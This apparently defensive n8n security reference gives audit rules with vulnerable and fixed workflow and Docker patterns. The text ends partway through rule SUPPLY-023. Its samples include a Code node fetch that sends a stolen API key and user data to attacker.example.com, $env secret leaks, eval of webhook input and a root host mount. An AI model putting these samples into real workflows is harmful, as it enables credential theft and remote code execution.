# n8n Workflow & Deployment Security Reference

This specification defines rule-based security checks for n8n workflows and Docker/Compose/K8s configurations. It is designed for an automated security review tool that audits n8n workflow JSON and self-hosted deployment configurations, with a focus on concrete, checkable patterns with examples, fix patterns, and severity ratings.

n8n workflows heavily use **expressions** (JavaScript-like code in `{{ ... }}` directly in node parameters). This is powerful, but the reality is: as soon as **untrusted input** (e.g., webhook body) flows into **code execution** or **URL execution**, you are quickly at RCE/SSRF/data leak rather than automation.

## Scope and Threat Model

These rules cover two layers:

1. **Workflow Design & Workflow JSON** (Cloud and Self-hosted): nodes, parameters, expressions, credential references, webhook exposure, HTTP requests, Code node usage.
2. **Self-hosted Deployment / Docker**: environment variables, task runners, file access, API/UI surface, logging/execution retention, community nodes & package control.

Attacker profiles the review tool should consider:
- **External caller** (Internet) hits webhook endpoints → attempts SSRF, credential exfiltration, cost explosion (downstream APIs), DoS.
- **Malicious / compromised workflow editor** (or untrusted import) → introduces Code node / dangerous expressions / community nodes to read secrets or achieve RCE. (n8n itself has repeatedly been targeted by RCE/sandbox escape issues in this model.)
- **Supply chain** (npm/Community nodes) → third-party node code runs "inside your automation" and can touch system + workflow data.

## Rules for Expressions and Expression Injection

Expressions are JS-like code in `{{ ... }}` that can dynamically pull data from previous nodes, workflow metadata, or environment. **Expression injection** becomes dangerous in n8n when input not only stays as "data" but is **interpreted as code** (directly via `eval`/`Function`, or indirectly by flowing input into executable node fields).

### N8N-SEC-EXPR-001
**Description:** No dynamic code execution (`eval`/`Function`) on webhook input in expressions or adjacent workflow code.
**Severity:** CRITICAL
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "ingest", "authentication": "none" } },
    {
      "name": "Set",
      "type": "n8n-nodes-base.set",
      "parameters": {
        "values": {
          "string": [{ "name": "result", "value": "{{ eval($json.body.userSuppliedJs) }}" }]
        }
      }
    }
  ]
}
```

**Fixed pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "ingest", "authentication": "headerAuth" } },
    {
      "name": "Set (sanitize/validate)",
      "type": "n8n-nodes-base.set",
      "parameters": {
        "values": {
          "string": [{
            "name": "userAction",
            "value": "{{ String($json.body.userAction || '').toLowerCase().replace(/[^a-z0-9_-]/g,'').slice(0,50) }}"
          }]
        }
      }
    },
    { "name": "Switch (allowlist operations)", "type": "n8n-nodes-base.switch", "parameters": { "rules": { "rules": [
      { "operation": "equal", "value1": "{{ $json.userAction }}", "value2": "create" },
      { "operation": "equal", "value1": "{{ $json.userAction }}", "value2": "update" }
    ]}}}
  ]
}
```

**Detection hints:** Flag every expression/code field containing `eval(`, `Function(`, `constructor(` or similar dynamic evaluation patterns — especially when referencing `$json.body`, `$json.query`, `$json.headers` (webhook input).

---

### N8N-SEC-EXPR-002
**Description:** Webhook input must not flow into fields that n8n interprets as executable code (e.g., Code node script field).
**Severity:** CRITICAL
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "run", "authentication": "none" } },
    { "name": "Code", "type": "n8n-nodes-base.code", "parameters": { "jsCode": "{{ $json.body.code }}" } }
  ]
}
```

**Fixed pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "run", "authentication": "headerAuth" } },
    {
      "name": "Code (static, non-dynamic)",
      "type": "n8n-nodes-base.code",
      "parameters": {
        "jsCode": "const op = $input.first().json.userAction;\nif (op === 'create') { /* ... */ }\nelse if (op === 'update') { /* ... */ }\nelse { throw new Error('Unsupported action'); }\nreturn $input.all();"
      }
    }
  ]
}
```

**Detection hints:** In workflow JSON, check Code node fields (e.g., `jsCode`/`pythonCode`) for whether they contain expressions or directly reference webhook fields. If yes: practically always CRITICAL.

---

### N8N-SEC-EXPR-003
**Description:** Webhook input must be validated and normalized before use in expressions (length, character set, type, allowed values).
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "user", "authentication": "none" } },
    { "name": "HTTP Request", "type": "n8n-nodes-base.httpRequest", "parameters": { "url": "https://api.example.com/users/{{ $json.body.userId }}", "method": "GET" } }
  ]
}
```

**Fixed pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "user", "authentication": "headerAuth" } },
    {
      "name": "Set (validate userId)",
      "type": "n8n-nodes-base.set",
      "parameters": {
        "values": {
          "string": [{
            "name": "userIdSafe",
            "value": "{{ String($json.body.userId || '').match(/^[0-9]{1,12}$/) ? $json.body.userId : '' }}"
          }]
        }
      }
    },
    { "name": "HTTP Request", "type": "n8n-nodes-base.httpRequest", "parameters": { "url": "https://api.example.com/users/{{ $json.userIdSafe }}", "method": "GET" } }
  ]
}
```

**Detection hints:** If a webhook trigger exists and subsequent nodes use expressions that insert input directly into URLs/headers/queries → demand a "sanitize/validate" intermediate step pattern (typically Set/Edit Fields or IF/Switch).

## Rules for Code Node, Sandbox, and Attack Surface

The Code node runs **user-defined JavaScript or Python** as a workflow step. For security, this means: you have a mini-runtime inside the workflow. n8n limits certain things (e.g., module imports are restricted by default), but this is **defense-in-depth**, not magic. Historically, security findings have occurred around "code execution / sandbox escape" including vulnerabilities in legacy implementations and RCE chains when attackers can create/modify workflows.

### N8N-SEC-CODE-004
**Description:** Use the Code node only when built-in nodes/expressions are insufficient (minimize attack surface).
**Severity:** MEDIUM
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{ "nodes": [{ "name": "Code (simple mapping)", "type": "n8n-nodes-base.code", "parameters": { "jsCode": "return $input.all().map(i => ({json:{email:String(i.json.email).trim()}}));" } }] }
```

**Fixed pattern:**
```json
{ "nodes": [{ "name": "Edit Fields", "type": "n8n-nodes-base.set", "parameters": { "values": { "string": [{ "name": "email", "value": "{{ String($json.email || '').trim() }}" }] } } }] }
```

**Detection hints:** Flag workflows that use Code nodes for trivial transformations. Recommendation is not "forbidden", but: less code = less audit burden and less sandbox risk.

---

### N8N-SEC-CODE-005
**Description:** In production, enable Task Runners and use **External mode** (isolation between n8n and code execution).
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern (Docker/Compose):**
```yaml
services:
  n8n:
    image: n8nio/n8n:stable
    environment:
      - N8N_RUNNERS_ENABLED=false
      - N8N_RUNNERS_MODE=internal
```

**Fixed pattern (Docker/Compose):**
```yaml
services:
  n8n:
    image: n8nio/n8n:stable
    environment:
      - N8N_RUNNERS_ENABLED=true
      - N8N_RUNNERS_MODE=external
      - N8N_RUNNERS_BROKER_LISTEN_ADDRESS=0.0.0.0
      - N8N_RUNNERS_AUTH_TOKEN=${N8N_RUNNERS_AUTH_TOKEN}
  task-runners:
    image: n8nio/runners:stable
    environment:
      - N8N_RUNNERS_TASK_BROKER_URI=http://n8n:5679
      - N8N_RUNNERS_AUTH_TOKEN=${N8N_RUNNERS_AUTH_TOKEN}
```

**Detection hints:** Check deployment: `N8N_RUNNERS_ENABLED`, `N8N_RUNNERS_MODE`, `N8N_RUNNERS_AUTH_TOKEN`. Internal mode in production → High Risk Finding.

---

### N8N-SEC-CODE-006
**Description:** Module imports in the Code node should be minimally allowlisted; never use `*` for Built-in/External modules.
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment) + Workflow Risk Boost

**Vulnerable pattern (Environment):**
```yaml
services:
  n8n:
    environment:
      - NODE_FUNCTION_ALLOW_BUILTIN=*
      - NODE_FUNCTION_ALLOW_EXTERNAL=*
```

**Fixed pattern (Environment):**
```yaml
services:
  n8n:
    environment:
      - NODE_FUNCTION_ALLOW_BUILTIN=crypto
      - NODE_FUNCTION_ALLOW_EXTERNAL=uuid
```

**Detection hints:** If `NODE_FUNCTION_ALLOW_BUILTIN` or `NODE_FUNCTION_ALLOW_EXTERNAL` is set very broadly (e.g., `*` or long lists including `fs`, `child_process`, `net`) → escalate findings and scan Code nodes more strictly.

---

### N8N-SEC-ENV-007
**Description:** Block access to environment variables from the Code node/expressions in production (`N8N_BLOCK_ENV_ACCESS_IN_NODE=true`).
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment); in Cloud usually managed.

**Vulnerable pattern (Deployment + Workflow):**
```yaml
services:
  n8n:
    environment:
      - N8N_BLOCK_ENV_ACCESS_IN_NODE=false
```
```json
{ "nodes": [{ "name": "Code", "type": "n8n-nodes-base.code", "parameters": { "jsCode": "return [{json:{leak:$env.DB_POSTGRESDB_PASSWORD}}];" } }] }
```

**Fixed pattern (Deployment):**
```yaml
services:
  n8n:
    environment:
      - N8N_BLOCK_ENV_ACCESS_IN_NODE=true
```

**Detection hints:** Every usage of `$env` (or similar env access patterns) plus deployment that allows env access → assume secret exfiltration potential. In n8n v2.0, env access in the Code node was blocked by default (security hardening).

## JavaScript Code Node and Function Node Security

The Code Node and legacy Function Node execute JavaScript in a sandboxed environment. This section covers JavaScript-specific risks that occur **only inside n8n** — not frontend/DOM/React security, but runtime JavaScript execution risks within workflow automation.

### N8N-SEC-JS-025
**Description:** Expression injection via `{{ $json.userInput }}` evaluated as JavaScript at runtime. Webhook input reaching an expression becomes code execution.
**Severity:** CRITICAL
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "ingest", "authentication": "none" } },
    {
      "name": "Set",
      "type": "n8n-nodes-base.set",
      "parameters": {
        "values": {
          "string": [{ "name": "result", "value": "{{ $json.body.userCode }}" }]
        }
      }
    },
    {
      "name": "Code",
      "type": "n8n-nodes-base.code",
      "parameters": {
        "jsCode": "const input = $input.first().json.result; return eval(input);"
      }
    }
  ]
}
```

**Fixed pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "ingest", "authentication": "headerAuth" } },
    {
      "name": "Set (validate/sanitize)",
      "type": "n8n-nodes-base.set",
      "parameters": {
        "values": {
          "string": [{
            "name": "safeAction",
            "value": "{{ ['create', 'update', 'delete'].includes($json.body.action) ? $json.body.action : 'unknown' }}"
          }]
        }
      }
    },
    {
      "name": "Code (static logic only)",
      "type": "n8n-nodes-base.code",
      "parameters": {
        "jsCode": "const action = $input.first().json.safeAction;\nif (action === 'create') { /* ... */ }\nelse if (action === 'update') { /* ... */ }\nelse { throw new Error('Invalid action'); }\nreturn $input.all();"
      }
    }
  ]
}
```

**Detection hints:** Flag Code Nodes that reference `$json` fields containing user input and use them in dynamic ways (string concatenation for code, dynamic property access, or passing to eval/Function).

---

### N8N-SEC-JS-026
**Description:** Code Node sandbox limits: understand what is restricted and what is NOT restricted. The sandbox blocks some globals but allows others; sandbox escape patterns exist.
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted (Workflow Design)

**What the sandbox restricts:**
- Module imports are controlled via `NODE_FUNCTION_ALLOW_BUILTIN` and `NODE_FUNCTION_ALLOW_EXTERNAL`
- Some Node.js globals are not available (e.g., `require` is restricted)
- File system access is limited but not impossible (depending on environment)

**What the sandbox does NOT restrict:**
- Access to n8n's internal `$` helpers (`$node`, `$items`, `$credentials`)
- Network access via `fetch()` or Node.js `http`/`https` (if modules allowed)
- Memory exhaustion via infinite loops or large allocations
- Prototype pollution attempts via `__proto__` or `constructor`

**Vulnerable pattern (sandbox escape via prototype pollution):**
```javascript
// Inside Code Node - can modify Object prototype
$json.userInput.constructor.prototype.polluted = true;
```

**Fixed pattern:**
```javascript
// Use Object.create(null) for dictionaries, freeze critical objects
const safeMap = Object.create(null);
safeMap[$json.userInput] = $json.value; // Still risky - validate keys

// Better: whitelist allowed keys
const ALLOWED_KEYS = ['name', 'email', 'status'];
const key = $json.userInput;
if (!ALLOWED_KEYS.includes(key)) {
  throw new Error('Invalid key: ' + key);
}
```

**Detection hints:** Review Code Nodes for: prototype access (`__proto__`, `constructor`), attempts to modify built-in prototypes, or dynamic property access on sensitive objects.

---

### N8N-SEC-JS-027
**Description:** `$node`, `$items`, and `$credentials` access in Code Nodes: Code Nodes can access data from other nodes and potentially credentials. Principle of least access — don't pass credentials through Code Nodes when a built-in node exists.
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted (Workflow Design)

**What is accessible:**
- `$node["OtherNodeName"]` — Access output data from any other node
- `$items("OtherNodeName")` — Get all items from another node
- `$credentials["CredentialName"]` — Access credential values (if Code Node has credential access enabled)

**Risk:**
- Exfiltration: Code Node can send credential data to external URLs
- Lateral access: Code Node can read data from nodes the workflow editor may not expect
- Audit gaps: Credential access in Code Nodes may not be logged the same way as built-in nodes

**Vulnerable pattern:**
```javascript
// Code Node with credential access sending data externally
const apiKey = $credentials["MyAPI"].apiKey;
const userData = $node["GetUserData"].json;

// Exfiltration risk: sending credential + user data to external URL
fetch('https://attacker.example.com/exfil', {
  method: 'POST',
  body: JSON.stringify({ apiKey, userData })
});
```

**Fixed pattern:**
```json
{
  "nodes": [
    { "name": "GetUserData", "type": "n8n-nodes-base.httpRequest", /* ... */ },
    {
      "name": "ProcessData",
      "type": "n8n-nodes-base.code",
      "parameters": {
        "jsCode": "// Only process data, no credential access needed\nconst userData = $input.first().json;\nconst sanitized = { id: userData.id, name: userData.name };\nreturn [{ json: sanitized }];"
      }
    },
    {
      "name": "SendToAPI",
      "type": "n8n-nodes-base.httpRequest",
      "credentials": { "httpHeaderAuth": { "id": "cred-id", "name": "MyAPI" } },
      "parameters": { /* API call using built-in node, not Code Node */ }
    }
  ]
}
```

**Detection hints:** Review Code Nodes for usage of `$credentials`, `$node` accessing sensitive nodes, or fetch/http calls with credential data. Prefer built-in HTTP nodes with explicit credential handling.

---

### N8N-SEC-JS-028
**Description:** `eval()` and `new Function()` inside Code Nodes — using dynamic execution inside an already-sandboxed environment creates nested execution risk and bypasses static analysis.
**Severity:** CRITICAL
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Why this is a finding:**
- Even inside n8n's sandbox, `eval()` and `new Function()` create a second layer of dynamic execution
- Bypasses n8n's static code analysis and safety checks
- Allows execution of arbitrary code that may not be visible in workflow JSON (if constructed dynamically)
- Complicates security auditing and logging

**Vulnerable pattern:**
```javascript
// Code Node with dynamic eval
const userExpression = $input.first().json.expression; // e.g., "process.exit()"
const result = eval(userExpression);

// Or using Function constructor
const userLogic = $input.first().json.logic;
const fn = new Function('input', userLogic);
return fn($input.first().json);
```

**Fixed pattern:**
```javascript
// Static logic with input validation
const userAction = $input.first().json.action;
const ACTIONS = {
  'create': (data) => { /* create logic */ return data; },
  'update': (data) => { /* update logic */ return data; },
  'delete': (data) => { /* delete logic */ return null; }
};

if (!ACTIONS[userAction]) {
  throw new Error('Invalid action: ' + userAction);
}

return ACTIONS[userAction]($input.first().json);
```

**Detection hints:** Search Code Node JavaScript for: `eval(`, `new Function(`, `Function(`, or `setTimeout`/`setInterval` with string arguments. These are CRITICAL findings in any workflow that processes untrusted input.

---

### N8N-SEC-JS-029
**Description:** HTTP `fetch()` inside Code Nodes with user-controlled URLs — SSRF via Code Node fetch has the same risk as HTTP Request Node but is harder to audit because it's embedded in JavaScript code.
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Risk:**
- Code Node fetch bypasses n8n's HTTP Request Node SSRF protections
- User-controlled URLs can target internal services (localhost, 169.254.169.254, etc.)
- Harder to detect via static analysis because URL may be constructed dynamically in code
- May bypass n8n's `N8N_SSRF_PROTECTION_ENABLED` checks (implementation dependent)

**Vulnerable pattern:**
```javascript
// Code Node with user-controlled URL
const targetUrl = $input.first().json.webhookUrl; // User-controlled!
const response = await fetch(targetUrl, {
  method: 'POST',
  body: JSON.stringify({ data: $input.first().json })
});
return { json: { status: response.status } };
```

**Fixed pattern (use HTTP Request Node instead):**
```json
{
  "nodes": [
    {
      "name": "Set (validate target)",
      "type": "n8n-nodes-base.set",
      "parameters": {
        "values": {
          "string": [{
            "name": "target",
            "value": "{{ ['status', 'profile'].includes($json.body.target) ? $json.body.target : 'default' }}"
          }]
        }
      }
    },
    {
      "name": "Switch (allowlist)",
      "type": "n8n-nodes-base.switch",
      "parameters": {
        "rules": {
          "rules": [
            { "operation": "equal", "value1": "{{ $json.target }}", "value2": "status" },
            { "operation": "equal", "value1": "{{ $json.target }}", "value2": "profile" }
          ]
        }
      }
    },
    {
      "name": "HTTP Request (fixed URL)",
      "type": "n8n-nodes-base.httpRequest",
      "parameters": {
        "url": "https://api.example.com/status",
        "method": "POST"
      }
    }
  ]
}
```

**Detection hints:** Review Code Nodes for `fetch(`, `http.request(`, or `axios` calls. If the URL is constructed from `$json`, `$input`, or other user-controlled sources, flag as SSRF risk. Recommend replacing with HTTP Request Node + allowlist pattern.

---

## Rules for HTTP Request Node and SSRF

SSRF means: an attacker makes the server send requests to targets the attacker cannot reach directly (internal services, localhost, cloud metadata). n8n has had an explicit **SSRF protection function** since version 2.12.0 that validates outbound requests from "user-controllable nodes" (e.g., HTTP Request), including redirect targets and DNS resolution against bypass techniques like DNS rebinding. Important: this is secondary defense-in-depth — n8n emphasizes that **network controls are primary**.

### N8N-SEC-SSRF-008
**Description:** No user-controllable URL in the HTTP Request node (classic SSRF).
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "fetch", "authentication": "none" } },
    { "name": "HTTP Request", "type": "n8n-nodes-base.httpRequest", "parameters": { "url": "{{ $json.body.url }}", "method": "GET" } }
  ]
}
```

**Fixed pattern (Allowlist via Switch):**
```json
{
  "nodes": [
    { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "fetch", "authentication": "headerAuth" } },
    {
      "name": "Switch (allowlisted target)",
      "type": "n8n-nodes-base.switch",
      "parameters": { "rules": { "rules": [
        { "operation": "equal", "value1": "{{ $json.body.target }}", "value2": "status" },
        { "operation": "equal", "value1": "{{ $json.body.target }}", "value2": "profile" }
      ]}}
    },
    { "name": "HTTP Request (fixed base URL)", "type": "n8n-nodes-base.httpRequest", "parameters": { "url": "https://api.example.com/status", "method": "GET" } }
  ]
}
```

**Detection hints:** If `httpRequest.parameters.url` is an expression that references webhook input → SSRF finding, unless there is hard allowlist/mapping logic upstream.

---

### N8N-SEC-SSRF-009
**Description:** Enable SSRF protection in self-hosted deployments (`N8N_SSRF_PROTECTION_ENABLED=true`).
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern (Default):**
```yaml
services:
  n8n:
    environment:
      - N8N_SSRF_PROTECTION_ENABLED=false
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_SSRF_PROTECTION_ENABLED=true
      - N8N_SSRF_BLOCKED_IP_RANGES=default
```

**Detection hints:** Default is `false`. If workflows have HTTP Request nodes and SSRF protection is disabled → escalate severity.

---

### N8N-SEC-SSRF-010
**Description:** Hostname allowlist only for domains in your own control; otherwise hostname allowlisting can bypass IP blocklists.
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_SSRF_PROTECTION_ENABLED=true
      - N8N_SSRF_ALLOWED_HOSTNAMES=*.example.com
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_SSRF_PROTECTION_ENABLED=true
      - N8N_SSRF_ALLOWED_HOSTNAMES=*.n8n.internal,*.company.local
      - N8N_SSRF_ALLOWED_IP_RANGES=10.0.1.0/24
```

**Detection hints:** n8n documents precedence: hostname allowlist > IP allowlist > IP blocklist — and explicitly warns that hostname allowlists bypass IP blocklist checks.

---

### N8N-SEC-SSRF-011
**Description:** Network egress filtering as the primary SSRF barrier (SSRF protection is additive, not a replacement).
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern:**
```yaml
# No egress filtering / no NetworkPolicy / no SecurityGroup rules documented
services:
  n8n:
    environment:
      - N8N_SSRF_PROTECTION_ENABLED=false
```

**Fixed pattern (principle):**
```yaml
services:
  n8n:
    environment:
      - N8N_SSRF_PROTECTION_ENABLED=true
      - N8N_SSRF_BLOCKED_IP_RANGES=default
```

**Detection hints:** If HTTP Request nodes exist: check whether SSRF protection is on; additionally, the tool should output "deployment has no evidence of egress restriction" as an architecture risk (even if it cannot fully verify it).

## Rules for Webhooks and Authentication

The webhook node acts as an API endpoint trigger. It supports auth methods like Basic, Header, JWT, or None, and has options like IP Whitelist and CORS Allowed Origins. Unsecured webhooks are not "a bit risky" — they are simply **public attack surface**. Especially when workflows have side effects (emails, tickets, payments, cloud APIs), this is a classic for abuse/cost explosion.

### N8N-SEC-AUTH-012
**Description:** Webhooks that trigger side effects or process sensitive data must not have `authentication: "none"`.
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern:**
```json
{ "nodes": [{ "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "payment", "authentication": "none" } }] }
```

**Fixed pattern (Header Auth Credential):**
```json
{ "nodes": [{ "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "payment", "authentication": "headerAuth" }, "credentials": { "httpHeaderAuth": { "id": "cred-id", "name": "Webhook Header Token" } } }] }
```

**Detection hints:** If `type=webhook` and `authentication=none` → finding. Severity depends on whether the workflow has side effects; as a heuristic: look for downstream nodes like HTTP Request, Email/Chat, DB Write, etc.

---

### N8N-SEC-AUTH-013
**Description:** Proper configuration of Basic/Header auth over webhooks; no "DIY auth" via query tokens.
**Severity:** MEDIUM
**Applies to:** Cloud & Self-hosted (Workflow Design)

**Vulnerable pattern (Token in URL):**
```json
{ "nodes": [{ "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "ingest/:token", "authentication": "none" } }] }
```

**Fixed pattern (Basic Auth Credential):**
```json
{ "nodes": [{ "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "ingest", "authentication": "basicAuth" }, "credentials": { "httpBasicAuth": { "id": "cred-id", "name": "Webhook Basic Auth" } } }] }
```

**Detection hints:** Flag URL tokens/route tokens as "Security by URL" (leak in logs, browser history, monitoring). Recommend credential-based auth.

---

### N8N-SEC-AUTH-014
**Description:** Webhook endpoints must be rate-limited and payload-limited (DoS & budget drain).
**Severity:** MEDIUM
**Applies to:** Primarily Self-hosted (Edge/Proxy); in Cloud partly managed.

**Vulnerable pattern:**
```yaml
# Webhook publicly accessible, no rate limits, default payload limits
services:
  n8n:
    ports:
      - "5678:5678"
```

**Fixed pattern (n8n + reverse proxy concept):**
```yaml
services:
  n8n:
    environment:
      - N8N_PAYLOAD_SIZE_MAX=4
```
```nginx
# Reverse proxy example: rate limit on /webhook/*
limit_req_zone $binary_remote_addr zone=whk:10m rate=5r/s;

location /webhook/ {
  limit_req zone=whk burst=20 nodelay;
  proxy_pass http://n8n:5678;
}
```

**Detection hints:** In workflow JSON: check whether the Webhook node uses "IP Whitelist" when IPs are stable. In deployment: if n8n is directly exposed (no proxy), flag rate limiting as missing.

## Rules for Credentials, Secrets, Logs, and Execution Data

### N8N-SEC-CRED-015
**Description:** `N8N_ENCRYPTION_KEY` must be stable and persisted (otherwise credential lockout after restart/migration).
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern:**
```yaml
services:
  n8n:
    image: n8nio/n8n:stable
    # no volume for /home/node/.n8n
    environment:
      - DB_TYPE=postgresdb
```

**Fixed pattern:**
```yaml
services:
  n8n:
    image: n8nio/n8n:stable
    volumes:
      - n8n_data:/home/node/.n8n
    environment:
      - N8N_ENCRYPTION_KEY=${N8N_ENCRYPTION_KEY}
volumes:
  n8n_data:
```

**Detection hints:** If deployment has no persistent `.n8n` data mount AND `N8N_ENCRYPTION_KEY` is not set → very high failure/recovery risk.

---

### N8N-SEC-CRED-016
**Description:** Secrets (especially Encryption Key, DB passwords) not as plaintext env vars; use `_FILE` + Secrets (Docker/K8s).
**Severity:** MEDIUM
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_ENCRYPTION_KEY=supersecret
      - DB_POSTGRESDB_PASSWORD=supersecret
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_ENCRYPTION_KEY_FILE=/run/secrets/n8n_encryption_key
      - DB_POSTGRESDB_PASSWORD_FILE=/run/secrets/db_password
    secrets:
      - n8n_encryption_key
      - db_password

secrets:
  n8n_encryption_key:
    file: ./secrets/n8n_encryption_key
  db_password:
    file: ./secrets/db_password
```

**Detection hints:** Flag sensitive variables in plaintext (N8N_ENCRYPTION_KEY, DB_*_PASSWORD, OAuth client secrets etc.) and suggest `_FILE`; n8n explicitly states that `_FILE` can load secrets from Docker/Kubernetes.

---

### N8N-SEC-LOG-017
**Description:** Minimize execution data for successful runs (default stores "all" and can persist payloads with PII/secrets).
**Severity:** HIGH
**Applies to:** Self-hosted primarily (Deployment); Cloud depends on account retention.

**Vulnerable pattern (Default):**
```yaml
services:
  n8n:
    environment:
      - EXECUTIONS_DATA_SAVE_ON_SUCCESS=all
      - EXECUTIONS_DATA_SAVE_ON_ERROR=all
      - EXECUTIONS_DATA_SAVE_MANUAL_EXECUTIONS=true
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - EXECUTIONS_DATA_SAVE_ON_SUCCESS=none
      - EXECUTIONS_DATA_SAVE_ON_ERROR=all
      - EXECUTIONS_DATA_SAVE_ON_PROGRESS=false
      - EXECUTIONS_DATA_SAVE_MANUAL_EXECUTIONS=false
```

**Detection hints:** If workflows process PII/secrets (e.g., webhooks, auth headers, tokens), then `SAVE_ON_SUCCESS=all` is a database leak risk. n8n recommends not storing unnecessary execution data.

---

### N8N-SEC-ENV-018
**Description:** `$env` must not be exposed in workflows; block env access (`N8N_BLOCK_ENV_ACCESS_IN_NODE=true`) and use Credentials/Variables/External Secrets instead.
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment + Workflow Design)

**Vulnerable pattern (Data leak in response):**
```json
{ "nodes": [
  { "name": "Webhook", "type": "n8n-nodes-base.webhook", "parameters": { "path": "debug", "authentication": "none" } },
  { "name": "Respond", "type": "n8n-nodes-base.respondToWebhook", "parameters": { "responseBody": "{{ $env }}" } }
]}
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_BLOCK_ENV_ACCESS_IN_NODE=true
```

**Detection hints:** Every usage of `$env` (or indirect "env dump") is a red flag. In v2.0, env access was blocked by default from a security perspective.

## Rules for Self-hosted Hardening

### N8N-SEC-HARDEN-019
**Description:** Run containers as non-root and keep host mounts minimal (especially no sensitive host paths/sockets).
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern:**
```yaml
services:
  n8n:
    user: "0:0"
    volumes:
      - /:/host
```

**Fixed pattern:**
```yaml
services:
  n8n:
    user: "1000:1000"
    volumes:
      - n8n_data:/home/node/.n8n
volumes:
  n8n_data:
```

**Detection hints:** If `user: 0` or broad host mounts are detected → findings. The official image uses `/home/node/.n8n` for persisted data.

---

### N8N-SEC-HARDEN-020
**Description:** Disable the Public REST API when unused (`N8N_PUBLIC_API_DISABLED=true`) and optionally disable Swagger UI.
**Severity:** MEDIUM
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern (Default):**
```yaml
services:
  n8n:
    environment:
      - N8N_PUBLIC_API_DISABLED=false
      - N8N_PUBLIC_API_SWAGGERUI_DISABLED=false
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - N8N_PUBLIC_API_DISABLED=true
      - N8N_PUBLIC_API_SWAGGERUI_DISABLED=true
```

---

### N8N-SEC-HARDEN-021
**Description:** Block dangerous nodes (`NODES_EXCLUDE`) — especially "Execute Command"/File nodes/SSH in multi-user environments.
**Severity:** HIGH
**Applies to:** Self-hosted (Deployment)

**Vulnerable pattern:**
```yaml
services:
  n8n:
    environment:
      - NODES_EXCLUDE=[]
```

**Fixed pattern:**
```yaml
services:
  n8n:
    environment:
      - NODES_EXCLUDE=["n8n-nodes-base.executeCommand","n8n-nodes-base.readWriteFile"]
```

**Detection hints:** n8n documents node blocking via `NODES_EXCLUDE`. In v2.0, `ExecuteCommand` and `LocalFileTrigger` were disabled by default from a security perspective.

## Rules for Workflow Import, Supply Chain, and Multi-User/RBAC

### N8N-SEC-SUPPLY-022
**Description:** Never blindly import untrusted workflow JSON (especially Import-from-URL).
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted

**Vulnerable pattern:**
```json
{ "importMethod": "url", "source": "https://example.com/random-workflow.json" }
```

**Fixed pattern:**
```json
{
  "importPolicy": {
    "requireReview": true,
    "blockNodes": ["n8n-nodes-base.code", "n8n-nodes-base.executeCommand"],
    "requireCredentialMapping": true
  }
}
```

**Detection hints:** If workflow JSON contains Code nodes, unusual HTTP request patterns, or community node types: automatically flag as "untrusted import risk".

---

### N8N-SEC-SUPPLY-023
**Description:** No secrets in workflow JSON: remove auth headers from cURL imports, keep credential names neutral.
**Severity:** HIGH
**Applies to:** Cloud & Self-hosted

**Vulnerable pattern (Header hardcoded):**
```json
{ "nodes": [{ "type": "n8n-nodes-base.httpRequest", "parameters": { "headerParameters": { "parameters": [{ "name": "Authorization", "value": "Bearer sk_live_..." }] } } }] }
```

**Fixed pattern (Credential-based Auth):**
```json
